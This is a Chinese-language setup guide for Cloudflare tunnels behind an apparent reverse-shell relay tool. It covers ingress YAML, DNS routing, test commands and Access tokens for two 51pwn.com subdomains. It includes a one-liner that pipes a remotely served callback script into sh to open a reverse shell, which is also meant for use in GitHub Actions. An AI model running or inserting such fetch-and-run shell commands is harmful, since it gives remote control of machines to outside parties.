# Cloudflared 隧道配置（云回连）

> English version: [cloudflared.md](cloudflared.md)

本文只讲「云回连 / P2P Web Reverse Shell」所依赖的 Cloudflare 隧道怎么配，**不涉及任何密钥、证书内容**。隧道凭据只保存在你自己运行 cloudflared 的环境里，本程序不读取、不保存。

## 你需要准备的东西

| 条件 | 说明 |
| --- | --- |
| 一个 Cloudflare 账号，域名已接入 Cloudflare | 只有接入 Cloudflare 的域名才能用 Tunnel |
| 一条**命名隧道**（named tunnel） | 快速隧道（trycloudflare）域名随机、不保证稳定，只适合临时测试 |
| 两个子域名 | 一个走 TCP（shell 回连），一个走 HTTP（下发回连脚本） |
| 能跑 cloudflared 的环境 | 宿主机、独立容器或系统服务均可，但必须能访问本服务的监听端口 |

默认示例（都可以在面板里改）：

- `rsh.51pwn.com` → shell 回连（TCP）
- `r18.51pwn.com` → 一键回连脚本下发（HTTP，任何路径都返回脚本）

## 下载与安装

- 发布页（含 Linux amd64/arm64、macOS、Windows 各架构）：<https://github.com/cloudflare/cloudflared/releases>
- macOS：`brew install cloudflared`
- Debian/Ubuntu：使用发布页的 `.deb`，或直接下载对应架构的单文件二进制
- Docker：可直接复用已有 cloudflared 容器，只需把 ingress 指向本服务

## 1. 创建命名隧道

```bash
cloudflared tunnel login          # 浏览器授权，生成 cert.pem（不要提交到仓库）
cloudflared tunnel create rcm     # 名字随意，记下隧道 ID
```

创建后会得到隧道 ID 与 credentials JSON 路径，后续 `config.yml` 会用到。

## 2. 配置 ingress（两个域名）

在 cloudflared 使用的 `config.yml` 里、`http_status:404` 兜底规则**之前**加入：

```yaml
tunnel: <隧道ID>
credentials-file: /path/to/<隧道ID>.json

ingress:
  # shell 回连（TCP）
  - hostname: rsh.51pwn.com
    service: tcp://host.docker.internal:4433

  # 一键回连脚本（HTTP）
  - hostname: r18.51pwn.com
    service: http://host.docker.internal:8088
    originRequest:
      httpHostHeader: r18.51pwn.com

  # 必须保留的兜底规则
  - service: http_status:404
```

**回源地址怎么写**（很关键）：

| cloudflared 运行位置 | shell 回源 | 脚本回源 |
| --- | --- | --- |
| 与本程序同机（裸机） | `tcp://127.0.0.1:4433` | `http://127.0.0.1:8088` |
| 独立容器 / 另一台机器 | `tcp://host.docker.internal:4433` | `http://host.docker.internal:8088` |

- 容器里 `127.0.0.1` 指的是**容器自己**，不是本服务，所以要用 `host.docker.internal`（Linux 宿主机需要 `extra_hosts: host.docker.internal:host-gateway`，Docker Desktop 自带）。
- 端口要与本服务实际监听一致：shell 默认 `4433`，Web/脚本默认 `8088`。

## 3. 配置 DNS（两个域名都要）

```bash
cloudflared tunnel route dns rcm rsh.51pwn.com
cloudflared tunnel route dns rcm r18.51pwn.com
```

等价于在 Cloudflare DNS 里各加一条 **proxied（橙色云）的 CNAME** 指向 `<隧道ID>.cfargotunnel.com`。只配 ingress 不配 DNS 是访问不通的。

## 4. 启动与自测

```bash
cloudflared tunnel run rcm        # 或用 docker / systemd 方式常驻
```

改完 `config.yml` 必须重启 cloudflared 才生效。

自测：

```bash
# shell 通道：把隧道映射到本机回环端口
cloudflared access tcp --hostname rsh.51pwn.com --url 127.0.0.1:4433
# 另开终端
nc 127.0.0.1 4433

# 脚本通道：应直接返回 shell 脚本
curl -fsSL https://r18.51pwn.com | head -3
```

`rsh.51pwn.com` 是 **TCP** ingress，浏览器直接访问或用普通 `nc` 连域名都不通，必须经 `cloudflared access`（一键回连脚本已自动处理这一步）。

## 5. 可选：Cloudflare Access 保护

给隧道域名加 Access 服务令牌后，回连时需要带凭据：

- 一键回连脚本：`curl -fsSL https://r18.51pwn.com | CF_ACCESS_CLIENT_ID=<id> CF_ACCESS_CLIENT_SECRET=<secret> sh`
- GitHub Actions 工作流：在仓库 Secrets 里配置 `CF_ACCESS_CLIENT_ID`、`CF_ACCESS_CLIENT_SECRET`

## 常见问题

| 现象 | 原因与处理 |
| --- | --- |
| 浏览器打开 `rsh.51pwn.com` 报错 | 正常，它是 TCP ingress，只能用 `cloudflared access` |
| `r18.51pwn.com` 返回 526/502 | DNS 未指向隧道，或 ingress 未配/未重启 cloudflared |
| 回连一直失败 | 检查回源是否误写成 `127.0.0.1`（容器场景应为 `host.docker.internal`），以及本服务 4433 是否已监听 |
| 改配置不生效 | `config.yml` 改动需要重启 cloudflared |

临时测试也可以直接用快速隧道：

```bash
cloudflared tunnel --url tcp://127.0.0.1:4433
```

把输出的随机域名填回面板即可；快速隧道不保证稳定，正式使用请用命名隧道。
